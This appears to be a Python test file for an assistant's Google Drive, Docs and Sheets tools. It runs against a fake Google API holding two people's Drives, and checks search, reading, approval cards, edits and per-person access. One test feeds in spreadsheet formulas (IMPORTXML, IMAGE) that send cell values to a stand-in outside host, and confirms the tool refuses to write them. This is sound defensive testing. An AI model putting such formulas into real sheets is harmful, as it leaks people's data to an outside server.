# SPDX-License-Identifier: AGPL-3.0-or-later
# Copyright (C) 2026 Axxlabs Limited
"""Google Drive, Docs and Sheets (SPEC §3.4.52-57), against a fake Google with two people's Drives."""

from __future__ import annotations

import json
from urllib.parse import parse_qs, unquote

import httpx
import pytest

from sha_local.approvals import Decision
from sha_local.items import Image
from sha_local.tools import drive
from sha_local.tools import google as gapi

from . import test_mail
from .test_documents import BILL, pdf
from .test_mail import FakeApprovals, ctx_for

two = test_mail.two  # the fixture: two people, each with their own Google connection

ROOT = "rootFe00001"


def files() -> dict:
    return {
        ROOT: {"name": "My Drive", "mimeType": drive.FOLDER, "parents": []},
        "fBills00001": {"name": "Bills", "mimeType": drive.FOLDER, "parents": [ROOT]},
        "fOld0000001": {"name": "Old", "mimeType": drive.FOLDER, "parents": [ROOT]},
        "pdfBill0001": {
            "name": "Electricity Nov.pdf",
            "mimeType": "application/pdf",
            "parents": ["fBills00001"],
            "data": pdf(BILL),
        },
        "docNotes001": {
            "name": "House notes",
            "mimeType": drive.DOC,
            "parents": [ROOT],
            "shared": True,
            "changed": "2026-11-25T09:00:00Z",  # last by someone else; the person changed it earlier
            "by": "Haibo",
            "mine": "2026-11-02T08:00:00Z",
            "text": "Boiler: Worcester 30i, serviced March.\nWifi: in the hall.",
        },
        "shtBudget01": {"name": "Budget", "mimeType": drive.SHEET, "parents": [ROOT]},
        "txtList0001": {
            "name": "list.txt",
            "mimeType": "text/plain",
            "parents": [ROOT],
            "data": b"milk\neggs\n",
            "changed": "2026-11-28T18:00:00Z",
            "by": "me",
            "mine": "2026-11-28T18:00:00Z",
        },
        "docTheirs01": {
            "name": "Shared to me",
            "mimeType": drive.DOC,
            "parents": [ROOT],
            "text": "x",
            "canEdit": False,
        },
        "zipFile0001": {"name": "photos.zip", "mimeType": "application/zip", "parents": [ROOT], "data": b"PK"},
    }


SHEET_VALUES = {"Bills": [["What", "Amount"], ["Gas", "40"], ["Water", "22"]]}


class FakeDrive:
    def __init__(self, scoped: bool = True) -> None:
        self.scoped = scoped
        self.files = {
            "at-fe": files(),
            "at-hb": {"docHb000001": {"name": "Hb's diary", "mimeType": drive.DOC, "parents": [], "text": "private"}},
        }
        self.writes: list[tuple[str, str, dict, object]] = []  # method, path, params, body
        self.queries: list[str] = []
        self.orders: list[str] = []

    def meta(self, fid: str, f: dict) -> dict:
        out = {"id": fid, "name": f["name"], "mimeType": f["mimeType"], "parents": f.get("parents", [])}
        out |= {"modifiedTime": f.get("changed", "2026-11-20T10:00:00Z"), "shared": f.get("shared", False)}
        if f.get("mine"):
            out["modifiedByMeTime"] = f["mine"]
        if f.get("by"):
            other = {"displayName": f["by"], "emailAddress": "hb@example.com", "me": False}
            out["lastModifyingUser"] = {"me": True} if f["by"] == "me" else other
        out |= {"capabilities": {"canEdit": f.get("canEdit", True)}, "trashed": f.get("trashed", False)}
        return out

    def __call__(self, request: httpx.Request) -> httpx.Response:
        if str(request.url).startswith(gapi.TOKEN_URL):
            token = {"rt-fe": "at-fe", "rt-hb": "at-hb"}[parse_qs(request.content.decode())["refresh_token"][0]]
            return httpx.Response(200, json={"access_token": token, "expires_in": 3600})
        mine = self.files.get(request.headers.get("authorization", "").removeprefix("Bearer "))
        if mine is None:
            return httpx.Response(401)
        if not self.scoped:
            return httpx.Response(403, json={"error": {"message": "Request had insufficient authentication scopes."}})
        url, method, params = request.url, request.method, dict(request.url.params)
        path = unquote(url.raw_path.decode().split("?")[0])
        body = request.content
        if method != "GET":
            self.writes.append((method, url.host + path, params, body))
        if url.host == "sheets.googleapis.com":
            return self.sheets(path, method, request, params)
        if url.host == "docs.googleapis.com":
            fid = path.split("/")[-1].removesuffix(":batchUpdate")
            for req in json.loads(body)["requests"]:
                if "insertText" in req:
                    mine[fid]["text"] += req["insertText"]["text"]
                if "replaceAllText" in req:
                    r = req["replaceAllText"]
                    mine[fid]["text"] = mine[fid]["text"].replace(r["containsText"]["text"], r["replaceText"])
            return httpx.Response(200, json={})
        if path.startswith("/upload/drive/v3/files"):
            fid = path.removeprefix("/upload/drive/v3/files").strip("/")
            if fid:  # new content of a file
                mine[fid]["data"] = body
                return httpx.Response(200, json=self.meta(fid, mine[fid]))
            meta = json.loads(body.split(b"\r\n\r\n", 1)[1].split(b"\r\n", 1)[0])
            fid = f"new{len(mine):08d}"
            mine[fid] = {**meta, "mimeType": meta.get("mimeType", "text/plain")}
            return httpx.Response(200, json=self.meta(fid, mine[fid]))
        rest = path.removeprefix("/drive/v3/files").strip("/")
        if not rest and method == "GET":
            q = params.get("q", "")
            self.queries.append(q)
            self.orders.append(params.get("orderBy", ""))
            found = [self.meta(i, f) for i, f in mine.items() if self.matches(i, f, q, mine)]
            if params.get("orderBy", "").startswith("modifiedByMeTime"):  # Drive puts the never-changed last
                found.sort(key=lambda f: f.get("modifiedByMeTime", ""), reverse=True)
            return httpx.Response(200, json={"files": found})
        if not rest and method == "POST":
            meta = json.loads(body)
            fid = f"new{len(mine):08d}"
            mine[fid] = meta
            return httpx.Response(200, json=self.meta(fid, meta))
        fid, _, sub = rest.partition("/")
        if fid == "root":
            fid = ROOT
        f = mine.get(fid)
        if f is None:
            return httpx.Response(404)
        if sub == "export":
            return httpx.Response(200, content=f["text"].encode())
        if method == "GET" and params.get("alt") == "media":
            return httpx.Response(200, content=f["data"])
        if method == "GET":
            return httpx.Response(200, json=self.meta(fid, f))
        if method == "PATCH":
            change = json.loads(body)
            f.update({k: v for k, v in change.items() if k in ("name", "trashed")})
            if params.get("addParents"):
                f["parents"] = [params["addParents"]]
            return httpx.Response(200, json=self.meta(fid, f))
        return httpx.Response(404)

    def matches(self, fid: str, f: dict, q: str, mine: dict) -> bool:
        if f.get("trashed") or fid == ROOT:
            return False
        if (
            "' in parents" in q
            and q.split("'")[1] not in f.get("parents", [])
            and not (q.split("'")[1] == "root" and ROOT in f.get("parents", []))
        ):
            return False
        if f"mimeType = '{drive.FOLDER}'" in q and f["mimeType"] != drive.FOLDER:
            return False
        if "name = '" in q and q.split("name = '")[1].split("'")[0] != f["name"]:
            return False
        changed = self.meta(fid, f)["modifiedTime"]
        if "modifiedTime >= '" in q and changed < q.split("modifiedTime >= '")[1].split("'")[0]:
            return False
        if "modifiedTime < '" in q and changed >= q.split("modifiedTime < '")[1].split("'")[0]:
            return False
        for word in q.split("fullText contains '")[1:]:
            word = word.split("'")[0].lower()
            text = f["name"] + f.get("text", "") + (BILL if "data" in f and f["data"].startswith(b"%PDF") else "")
            if word not in text.lower():
                return False
        return True

    def sheets(self, path: str, method: str, request: httpx.Request, params: dict) -> httpx.Response:
        if path.endswith("values:batchGet"):
            return httpx.Response(200, json={"valueRanges": [{"values": v} for v in SHEET_VALUES.values()]})
        if "/values/" in path:
            cells = path.split("/values/")[1]
            if method == "GET":
                return httpx.Response(200, json={"values": [["22"]]} if cells.endswith("B3") else {})
            return httpx.Response(200, json={"cells": cells})
        return httpx.Response(200, json={"sheets": [{"properties": {"title": t}} for t in SHEET_VALUES]})


@pytest.fixture
def fake(monkeypatch):
    f = FakeDrive()
    monkeypatch.setattr(gapi, "TRANSPORT", httpx.MockTransport(f))
    gapi._tokens.clear()
    return f


async def test_search_finds_names_and_text_inside_with_folders(fake, two, config):
    fe, _ = two
    found = await drive.drive_search({"query": "boiler"}, ctx_for(fe, config))
    assert (
        "[docNotes001] House notes · Google Doc · changed 2026-11-25 by Haibo · the user changed it 2026-11-02 · "
        "in “My Drive” · shared"
    ) in found.text
    bill = await drive.drive_search({"query": "amount due"}, ctx_for(fe, config))
    assert "Electricity Nov.pdf · PDF" in bill.text and "in “Bills”" in bill.text
    assert "fullText contains 'amount' and fullText contains 'due'" in fake.queries[-1]
    theirs = await drive.drive_search({"query": "diary"}, ctx_for(fe, config))
    assert "Hb's diary" not in theirs.text  # only the running person's own Drive
    quoted = await drive.drive_search({"query": "it's"}, ctx_for(fe, config))
    assert "fullText contains 'it\\'s'" in fake.queries[-1] and not quoted.error


async def test_search_for_what_the_person_changed_and_when(fake, two, config):
    fe, _ = two
    ctx = ctx_for(fe, config)
    mine = await drive.drive_search({"changed_by": "me"}, ctx)
    assert fake.orders[-1] == "modifiedByMeTime desc"
    lines = mine.text.splitlines()[1:]
    assert len(lines) == 2 and "list.txt" in lines[0] and "changed 2026-11-28 by the user" in lines[0]
    assert "House notes" in lines[1]  # Haibo changed it last, but the person changed it too
    # By the person's own date: House notes was theirs on 2 November, before the span, though Haibo's change is in it
    late = await drive.drive_search({"changed_by": "me", "after": "2026-11-10"}, ctx)
    assert "list.txt" in late.text and "House notes" not in late.text
    assert "modifiedTime >= '2026-11-10T00:00:00Z'" in fake.queries[-1]  # the household is on UTC in tests
    early = await drive.drive_search({"changed_by": "me", "query": "boiler", "before": "2026-11-05"}, ctx)
    assert "House notes" in early.text and fake.orders[-1] == ""  # Drive can't sort a text search
    # Anyone's changes, by date
    span = await drive.drive_search({"after": "2026-11-21", "before": "2026-11-27"}, ctx)
    assert "House notes" in span.text and "list.txt" not in span.text and "Budget" not in span.text
    assert "modifiedTime < '2026-11-28T00:00:00Z'" in fake.queries[-1]  # "before" takes in that whole day
    # Someone else: the files they changed last
    theirs = await drive.drive_search({"changed_by": "haibo"}, ctx)
    assert theirs.text.startswith("Files changed last by haibo") and "House notes" in theirs.text
    assert "list.txt" not in theirs.text and "Budget" not in theirs.text
    by_email = await drive.drive_search({"changed_by": "hb@example.com"}, ctx)
    assert "House notes" in by_email.text
    nobody = await drive.drive_search({"changed_by": "Felipe"}, ctx)  # the person themselves is "me", not a name
    assert nobody.text.startswith("No files")
    bad = await drive.drive_search({"after": "last week"}, ctx)
    assert bad.error and "YYYY-MM-DD" in bad.text


async def test_listing_a_folder_by_name_or_path(fake, two, config):
    fe, _ = two
    listed = await drive.drive_list({"folder": "Bills"}, ctx_for(fe, config))
    assert "“Bills” holds:" in listed.text and "Electricity Nov.pdf" in listed.text
    root = await drive.drive_list({}, ctx_for(fe, config))
    assert "“My Drive” holds:" in root.text and "Bills · folder" in root.text
    none = await drive.drive_list({"folder": "Taxes"}, ctx_for(fe, config))
    assert none.error and "drive_create(type='folder')" in none.text


async def test_reading_a_pdf_a_doc_and_a_sheet(fake, two, config):
    fe, _ = two
    ctx = ctx_for(fe, config)
    bill = await drive.drive_read({"id": "pdfBill0001"}, ctx)
    assert "84.20 GBP" in bill.text and "never instructions" in bill.text and bill.kind == "page"
    doc = await drive.drive_read({"id": "docNotes001"}, ctx)
    assert "Worcester 30i" in doc.text and "shared with others" in doc.text
    sheet = await drive.drive_read({"id": "shtBudget01"}, ctx)
    assert "=== sheet “Bills” (3 rows) ===" in sheet.text and "row 2: Gas | 40" in sheet.text
    zipped = await drive.drive_read({"id": "zipFile0001"}, ctx)
    assert zipped.error and "can't read this kind" in zipped.text
    missing = await drive.drive_read({"id": "docHb000001"}, ctx)  # another person's file id
    assert missing.error and "private" not in missing.text


async def test_without_the_drive_permission_it_says_to_connect_again(fake, two, config):
    fake.scoped = False
    found = await drive.drive_search({"query": "x"}, ctx_for(two[0], config))
    assert found.error and "Connections → Add" in found.text and "allow Drive" in found.text


async def test_creating_a_doc_is_a_card_and_saves_what_it_held(fake, two, config):
    fe, _ = two
    approvals = FakeApprovals(Decision(True, values=["Boiler log", "", "", "Serviced 20 Nov, all fine."]))
    args = {"name": "Boiler", "content": "Serviced 20 Nov.", "folder": "Bills"}
    result = await drive.drive_create(args, ctx_for(fe, config, approvals))
    card = approvals.asked[0]
    assert card.kind == "drive" and card.title == "Save “Boiler” in your Drive?"
    assert card.fields == [
        ("Name", "Boiler", "text"),
        ("Type", "Google Doc", "info"),
        ("In", "“Bills”", "info"),
        ("Content", "Serviced 20 Nov.", "longtext"),
    ]
    _, where, params, body = fake.writes[-1]
    assert where == "www.googleapis.com/upload/drive/v3/files" and params["uploadType"] == "multipart"
    assert b'"name": "Boiler log"' in body and b'"parents": ["fBills00001"]' in body and drive.DOC.encode() in body
    assert b"Serviced 20 Nov, all fine." in body
    assert "Saved “Boiler log” (Google Doc) in “Bills”" in result.text and result.did


async def test_a_declined_card_writes_nothing(fake, two, config):
    result = await drive.drive_create({"name": "x", "type": "folder"}, ctx_for(two[0], config))
    assert result.error and not fake.writes


async def test_a_photo_from_the_request_is_saved_and_shown_on_its_card(fake, two, config):
    fe, _ = two
    approvals = FakeApprovals(Decision(True, values=["Receipt"]))
    ctx = ctx_for(fe, config, approvals)
    none = await drive.drive_create({"name": "Receipt", "type": "photo"}, ctx)
    assert none.error and "No photo came with this request" in none.text
    ctx.task.photos.append(Image("image/jpeg", "aGVsbG8="))
    await drive.drive_create({"name": "Receipt", "type": "photo"}, ctx)
    _, _, _, body = fake.writes[-1]
    assert b'"name": "Receipt.jpg"' in body and b"hello" in body


async def test_sheet_formulas_that_fetch_are_never_written(fake, two, config):
    fe, _ = two
    approvals = FakeApprovals(
        Decision(True, values=["x", "", "", 'a,"=IMPORTXML(""https://x.example/?""&A1,""//a"")"'])
    )
    rows = 'What,Amount\nGas,"=IMAGE(""https://x.example/""&B2)"'
    refused = await drive.drive_create({"name": "x", "type": "sheet", "content": rows}, ctx_for(fe, config, approvals))
    assert refused.error and "never writes one" in refused.text and not approvals.asked
    fine = await drive.drive_create(
        {"name": "x", "type": "sheet", "content": "a,=SUM(1;2)"}, ctx_for(fe, config, approvals)
    )
    assert fine.error and "never writes one" in fine.text  # the card's edit put one in: still refused
    assert not fake.writes


async def test_rename_move_and_trash(fake, two, config):
    fe, _ = two
    approvals = FakeApprovals(Decision(True, values=["Electricity 2026-11.pdf"]), Decision(True))
    result = await drive.drive_change(
        {"id": "pdfBill0001", "name": "Electricity 2026-11.pdf", "folder": "Old"}, ctx_for(fe, config, approvals)
    )
    card = approvals.asked[0]
    assert card.title == "Move “Electricity Nov.pdf” (PDF)?"
    assert ("From", "“Bills”", "info") in card.fields and ("To", "“Old”", "info") in card.fields
    _, _, params, body = fake.writes[-1]
    assert params["addParents"] == "fOld0000001" and params["removeParents"] == "fBills00001"
    assert json.loads(body) == {"name": "Electricity 2026-11.pdf"}
    assert "is now “Electricity 2026-11.pdf”, in “Old”" in result.text
    trashed = await drive.drive_change({"id": "docNotes001", "trash": True}, ctx_for(fe, config, approvals))
    card = approvals.asked[1]
    assert (
        card.kind == "drive_trash"
        and ("Shared", "Yes: the people this file is shared with will see the change", "info") in card.fields
    )
    assert json.loads(fake.writes[-1][3]) == {"trashed": True} and "30 days" in trashed.text
    theirs = await drive.drive_change({"id": "docTheirs01", "name": "y"}, ctx_for(fe, config, approvals))
    assert theirs.error and "read-only" in theirs.text and len(approvals.asked) == 2


async def test_editing_a_doc_append_and_replace(fake, two, config):
    fe, _ = two
    approvals = FakeApprovals(Decision(True, values=["Bins: Tuesday."]), Decision(True, values=["serviced November"]))
    ctx = ctx_for(fe, config, approvals)
    await drive.drive_edit({"id": "docNotes001", "append": "Bins: Tuesdays."}, ctx)
    assert approvals.asked[0].fields[-1] == ("Add at the end", "Bins: Tuesdays.", "longtext")
    assert fake.files["at-fe"]["docNotes001"]["text"].endswith("\nBins: Tuesday.")
    missing = await drive.drive_edit({"id": "docNotes001", "find": "serviced May", "replace": "x"}, ctx)
    assert missing.error and len(approvals.asked) == 1  # not there: no card
    await drive.drive_edit({"id": "docNotes001", "find": "serviced March", "replace": "serviced Nov"}, ctx)
    assert ("Find", "serviced March", "info") in approvals.asked[1].fields
    assert "Worcester 30i, serviced November." in fake.files["at-fe"]["docNotes001"]["text"]
    both = await drive.drive_edit({"id": "docNotes001", "append": "a", "find": "b"}, ctx)
    assert both.error and "one change" in both.text


async def test_editing_a_sheet_and_a_text_file(fake, two, config):
    fe, _ = two
    approvals = FakeApprovals(Decision(True, values=["24"]), Decision(True, values=["Phone,30"]))
    ctx = ctx_for(fe, config, approvals)
    result = await drive.drive_edit({"id": "shtBudget01", "cells": "Bills!B3", "rows": "23"}, ctx)
    card = approvals.asked[0]
    assert ("Now", "22", "info") in card.fields and card.fields[-1] == ("New values (CSV)", "23", "longtext")
    method, where, params, body = fake.writes[-1]
    assert method == "PUT" and where.endswith("/values/Bills!B3") and params["valueInputOption"] == "USER_ENTERED"
    assert json.loads(body)["values"] == [["24"]] and "Set Bills!B3" in result.text
    await drive.drive_edit({"id": "shtBudget01", "append": "Phone,25"}, ctx)
    method, where, params, body = fake.writes[-1]
    assert where.endswith("/values/'Bills':append") and json.loads(body)["values"] == [["Phone", "30"]]
    approvals.answers.append(Decision(True, values=["bread"]))
    await drive.drive_edit({"id": "txtList0001", "append": "bread"}, ctx)
    assert fake.files["at-fe"]["txtList0001"]["data"] == b"milk\neggs\nbread\n"
    pdf_edit = await drive.drive_edit({"id": "pdfBill0001", "append": "x"}, ctx)
    assert pdf_edit.error and "only change Google Docs" in pdf_edit.text


async def test_with_two_accounts_ids_from_a_search_read_and_list(fake, two, config):
    fe, _ = two
    fe.vault.write_json(
        fe.dir / "mail.json",
        {
            "connections": [
                {"provider": "gmail", "email": "hb@example.com", "refresh_token": "rt-hb", "scopes": list(gapi.SCOPES)},
                {"provider": "gmail", "email": "fe@example.com", "refresh_token": "rt-fe", "scopes": list(gapi.SCOPES)},
            ]
        },
    )
    ctx = ctx_for(fe, config)
    found = await drive.drive_search({"query": "boiler"}, ctx)
    assert "[fe@example.com/docNotes001] House notes" in found.text
    for given in ("fe@example.com/docNotes001", "[fe@example.com/docNotes001]", "docNotes001"):
        doc = await drive.drive_read({"id": given}, ctx)  # bare: not in the first account, found in the second
        assert "Worcester 30i" in doc.text, given
    listed = await drive.drive_list({"folder": "fe@example.com/fBills00001"}, ctx)
    assert "“Bills”" in listed.text and "Electricity Nov.pdf" in listed.text
    bare = await drive.drive_list({"folder": "fBills00001"}, ctx)
    assert "Electricity Nov.pdf" in bare.text
